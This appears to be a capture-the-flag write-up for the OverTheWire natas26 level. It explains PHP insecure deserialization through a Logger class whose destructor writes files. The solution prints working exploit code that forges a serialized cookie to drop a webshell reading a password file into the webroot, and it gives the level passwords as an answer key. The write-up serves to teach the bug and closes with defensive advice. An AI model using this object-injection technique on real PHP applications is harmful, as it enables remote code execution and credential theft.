INSTRUCTION:

http://natas26.natas.labs.overthewire.org
username: natas26   password: oGgWAJ7zcGT28vYazGo4rkhOPDhBu34T
A page that draws lines from coordinates you submit, and remembers them between visits. "View sourcecode" available. Goal: natas27 password.

SOLUTION:

source: the drawing history is stored in a cookie called "drawing" as base64( serialize( ...objects... ) ), and on load the app does:
  $object = unserialize(base64_decode($_COOKIE["drawing"]));
it unserializes data straight from MY cookie. theres also a Logger class lying around in the source:
  class Logger{
     private $logFile; private $initMsg; private $exitMsg;
     function __destruct(){ file_put_contents($this->logFile, $this->initMsg, FILE_APPEND); ... }
  }
when ANY Logger object is destroyed (end of script), its __destruct WRITES $initMsg into the file $logFile. since i control the cookie, i control what object gets created on unserialize, so i forge a Logger whose logFile is a .php inside the public img/ folder and whose initMsg is my php payload. this is a PHP object injection / insecure deserialization -> write-a-webshell.

i build the cookie with a local php script (the private props matter for the serialized format):
  class Logger{
      private $logFile = "img/vuln.php";
      private $initMsg = "<?php echo file_get_contents('/etc/natas_webpass/natas27'); ?>";
      private $exitMsg = "<?php echo file_get_contents('/etc/natas_webpass/natas27'); ?>";
  }
  echo urlencode(base64_encode(serialize(new Logger())));

then:
1. set that string as my "drawing" cookie and load natas26 once. the page finishes, Logger::__destruct fires, and my php gets written to /var/www/natas/natas26/img/vuln.php.
2. browse to the dropped shell:
   http://natas26.natas.labs.overthewire.org/img/vuln.php
it executes and prints:
55TBjpPZUUJgVP5b3BnbG6ON9uDPVzCJ

password for natas27:
55TBjpPZUUJgVP5b3BnbG6ON9uDPVzCJ

KNOWLEDGE:

insecure deserialization: calling unserialize() (php), pickle.loads (python), readObject (java)... on attacker-controlled data lets the attacker instantiate arbitrary objects with arbitrary properties. by itself thats bad; it becomes RCE when the codebase contains a "gadget", a class with a magic method (__destruct, __wakeup, __toString) that does something dangerous with those properties. here Logger::__destruct writes a file, so i forged a Logger that writes a php webshell into the webroot. never unserialize untrusted input; use a plain data format (JSON) and rebuild objects yourself, or sign the blob.
